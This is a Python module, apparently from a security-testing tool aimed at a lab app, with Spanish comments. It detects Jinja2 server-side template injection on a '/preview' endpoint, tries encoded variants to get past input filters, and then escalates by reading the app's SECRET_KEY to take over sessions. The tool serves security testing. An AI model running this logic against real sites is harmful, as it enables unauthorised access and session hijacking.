"""SSTI en /preview: la plantilla se renderiza con datos del usuario.

Deteccion: se pide evaluar una expresion cuyo resultado no aparece en
ninguna parte de la pagina (7*7=49 no esta en el HTML del lab), asi que
verlo prueba que el motor la evaluo y no la reflejo.

Tras confirmar, `exploit.ssti_impact` mide hasta donde llega esa
evaluacion: leer `config['SECRET_KEY']` es el salto que convierte la
inyeccion en toma de sesiones.
"""
from attacks import exploit
from attacks.mutations import mutate

KEY = "ssti"
SHARED_SESSION = False


def _try(attacker, url, payload, expected):
    r = attacker._get(url, params={"template": payload})
    if r is None or r.status_code != 200:
        return None
    body = r.text or ""
    # El payload devuelto tal cual es reflejo, no evaluacion.
    if payload in body:
        return None
    return body if expected in body else None


def run(attacker):
    attacker._start_clock()
    url = f"{attacker.base_url}/preview"
    payloads = attacker.payloads(KEY)

    def _hit(payload, expected, via):
        result = attacker._ok(
            KEY, f"{url}?template={payload}",
            payload=payload,
            snippet=f"Expresion evaluada a {expected}",
            description="Server-Side Template Injection en Jinja2.",
            evidence={"expression": payload, "result": expected,
                      "via": via},
        )
        return exploit.attach(result, exploit.ssti_impact(attacker))

    for payload, expected in payloads:
        if _try(attacker, url, payload, expected) is not None:
            return _hit(payload, expected, "payload directo")

    # Segunda ola: variantes codificadas, por si hay un filtro de entrada.
    # Cuesta peticiones, asi que se omite en modo fast (e2e/CI).
    if not getattr(attacker, "fast", False):
        for payload, expected in payloads:
            for variant in mutate(payload, "ssti"):
                if _try(attacker, url, variant, expected) is not None:
                    return _hit(variant, expected, "evasion")

    return attacker._fail(KEY, url, payload=payloads[0][0])
